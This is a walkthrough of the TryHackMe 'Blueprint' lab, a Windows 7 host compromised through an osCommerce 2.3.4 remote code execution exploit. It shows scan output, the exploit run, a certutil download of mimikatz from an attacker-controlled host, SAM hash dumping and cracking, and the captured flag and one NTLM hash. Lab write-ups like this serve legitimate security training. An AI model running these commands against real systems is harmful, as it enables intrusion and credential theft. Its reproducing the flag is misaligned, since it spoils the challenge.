---
title: "[TryHackMe] - Blueprint"
date: 2026-04-24 17:00:00 +0700
categories: [Windows]
tags: [Windows, Tryhackme, Writeup]
---



# THM - Blueprint

## Recon

### Nmap Scan Result


Nmap scan report for 10.48.186.72
Host is up (0.28s latency).
Not shown: 65522 closed tcp ports (reset)

PORT STATE SERVICE VERSION
80/tcp open http Microsoft IIS httpd 7.5
135/tcp open msrpc Microsoft Windows RPC
139/tcp open netbios-ssn Microsoft Windows netbios-ssn
443/tcp open ssl/http Apache httpd 2.4.23 (OpenSSL/1.0.2h PHP/5.6.28)
445/tcp open microsoft-ds Windows 7 Home Basic 7601 Service Pack 1
3306/tcp open mysql MariaDB 10.3.23 or earlier (unauthorized)
8080/tcp open http Apache httpd 2.4.23 (OpenSSL/1.0.2h PHP/5.6.28)

49152/tcp open msrpc
49153/tcp open msrpc
49154/tcp open msrpc
49160/tcp open msrpc
49164/tcp open msrpc
49179/tcp open msrpc


---

### Key Findings

From the scan results:

- Windows 7 Home Basic SP1 (7601) — outdated OS
- IIS 7.5 on port 80
- Apache 2.4.23 (Win32) on ports 443 and 8080
- osCommerce 2.3.4 exposed (directory listing enabled)
- PHP 5.6.28 (end-of-life)
- OpenSSL 1.0.2h (outdated)
- MSRPC exposed (135 + high RPC ports)
- NetBIOS (139) and SMB (445) enabled
- MariaDB/MySQL (3306) accessible but unauthorized
- HTTP TRACE method enabled
- Expired SSL certificate (CN=localhost)
- SMB allows guest enumeration

---

### Additional Notes

Directory listing reveals:


/oscommerce-2.3.4/
/oscommerce-2.3.4/catalog/
/oscommerce-2.3.4/docs/


SMB Information:

- Hostname: BLUEPRINT
- Workgroup: WORKGROUP
- Guest access enabled
- Message signing disabled

---

## Vulnerability Research

### Searchsploit - osCommerce 2.3.4


searchsploit oscommerce 2.3.4


Results:

- SQL Injection (multiple vectors)
- Arbitrary File Upload
- Remote Code Execution (RCE)

---

### Analysis

Relevant vulnerabilities:

- Multiple SQL Injection points
- Arbitrary File Upload
- Remote Code Execution (RCE)

---

### Attack Strategy

1. Prioritize **Remote Code Execution**
2. Alternative: **File Upload → web shell**
3. SQL Injection for potential credential harvesting

---

## Exploitation

### Exploit Acquisition


searchsploit -m 50128

Exploit: osCommerce 2.3.4.1 - Remote Code Execution (2)
Path : /usr/share/exploitdb/exploits/php/webapps/50128.py
Verified: False


---

### Execution


python3 50128.py http://10.48.141.52:8080/oscommerce-2.3.4/catalog


---

### Result


[] Install directory still available, the host likely vulnerable to the exploit.
[] Testing injecting system command to test vulnerability

User: nt authority\system


Successfully obtained:

- Command execution
- Privilege: **NT AUTHORITY\SYSTEM**

---

## Post-Exploitation

### Initial Access


RCE_SHELL$ dir


Current directory:


C:\xampp\htdocs\oscommerce-2.3.4\catalog\install\includes


Indicates usage of:

- XAMPP
- Web root: `C:\xampp\htdocs\`

---

### Directory Navigation


RCE_SHELL$ cd .. && dir

C:\xampp\htdocs\oscommerce-2.3.4\catalog\install


Contents:

- install.php
- oscommerce.sql
- rpc.php
- folders: includes, images, templates

---

Navigate further:


RCE_SHELL$ cd .. && cd .. && cd .. && dir

C:\xampp\htdocs\oscommerce-2.3.4


---

### Flag Discovery

Check Administrator desktop:


RCE_SHELL$ cmd /c "dir C:\Users\Administrator\Desktop"

root.txt.txt


Retrieve flag:


RCE_SHELL$ more C:\Users\Administrator\Desktop\root.txt.txt

THM{aea1e3ce6fe7f89e10cea833ae009bee}


---

## Credential Dumping (Mimikatz)

### Upload Mimikatz

Attacker machine:

```bash
python3 -m http.server 80

Target:

RCE_SHELL$ certutil -urlcache -f http://<ATTACKER-IP>/mimikatz.exe mimikatz.exe

Verify:

RCE_SHELL$ dir
Execute Mimikatz
RCE_SHELL$ cmd /c mimikatz.exe "lsadump::sam" exit
Dumped Credentials
User : Administrator
Hash NTLM: [REDACTED]

User : Lab
Hash NTLM: 30e87bf999828446a1c1209ddde4c450
Hash Cracking
Attempt with John
john --format=NT hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
Attempt with Hashcat
hashcat -m 1000 hash.txt /usr/share/wordlists/rockyou.txt

Result:

Status: Exhausted
Recovered: 0/1
Online Hash Lookup

Hash checked using:

https://ntlm.pw/

Result:

NTLM Hash: 30e87bf999828446a1c1209ddde4c450
Password : [REDACTED]
Conclusion
Target vulnerable via osCommerce RCE
Full SYSTEM access achieved
Sensitive file (root flag) retrieved
NTLM hash extracted from SAM
Password recovered via online hash database
